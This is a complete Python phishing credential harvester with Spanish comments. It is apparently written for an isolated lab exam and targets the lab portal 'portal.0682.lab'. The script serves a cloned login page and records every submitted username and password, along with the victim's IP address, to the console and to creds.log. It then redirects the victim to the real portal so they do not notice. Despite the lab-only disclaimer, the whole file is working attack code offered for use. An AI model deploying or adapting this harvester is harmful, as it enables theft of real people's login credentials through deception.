#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
harvester.py  -  Captador de credenciales para LABORATORIO AISLADO (examen 0682)

USO EXCLUSIVO en el propio laboratorio, contra cuentas de prueba creadas por el autor.
Publica la pagina clon (index.html) y registra EN VIVO lo que escribe la victima,
luego la redirige al portal legitimo para no levantar sospechas.

Ejecutar en el KALI atacante (172.16.68.20):
    sudo python3 harvester.py
"""
import http.server, socketserver, urllib.parse, datetime, os, sys

PUERTO      = 80
PORTAL_REAL = "https://portal.0682.lab/"   # a donde se redirige tras "iniciar sesion"
DIR         = os.path.dirname(os.path.abspath(__file__))
LOG         = os.path.join(DIR, "creds.log")


class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *a, **k):
        super().__init__(*a, directory=DIR, **k)

    def log_message(self, f, *a):   # silenciar el log HTTP por defecto
        pass

    def do_GET(self):
        if self.path in ("/", ""):
            self.path = "/index.html"
        return super().do_GET()

    def do_POST(self):
        if self.path.split("?")[0] == "/login":
            n = int(self.headers.get("Content-Length", 0))
            d = urllib.parse.parse_qs(self.rfile.read(n).decode("utf-8", "replace"))
            u = d.get("usuario", [""])[0]
            c = d.get("clave",   [""])[0]
            ip = self.client_address[0]
            ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            linea = f"[{ts}] IP={ip}  USUARIO={u}  CLAVE={c}"
            print("\n" + "=" * 60 + "\n  [+] CREDENCIAL CAPTURADA\n      " + linea + "\n" + "=" * 60)
            with open(LOG, "a", encoding="utf-8") as fh:
                fh.write(linea + "\n")
            self.send_response(302)
            self.send_header("Location", PORTAL_REAL)
            self.end_headers()
        else:
            self.send_response(404)
            self.end_headers()


# Servidor MULTIHILO: evita que el navegador (que abre varias conexiones) lo bloquee
class S(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


if __name__ == "__main__":
    os.chdir(DIR)
    print(f"[*] Clon publicado en http://0.0.0.0:{PUERTO}  (Ctrl+C para detener)")
    print(f"[*] Credenciales -> {LOG}\n[*] Esperando a la victima...")
    try:
        with S(("", PUERTO), Handler) as h:
            h.serve_forever()
    except PermissionError:
        print("[!] El puerto 80 requiere privilegios. Usa: sudo python3 harvester.py")
        sys.exit(1)
    except KeyboardInterrupt:
        print("\n[*] Detenido.")
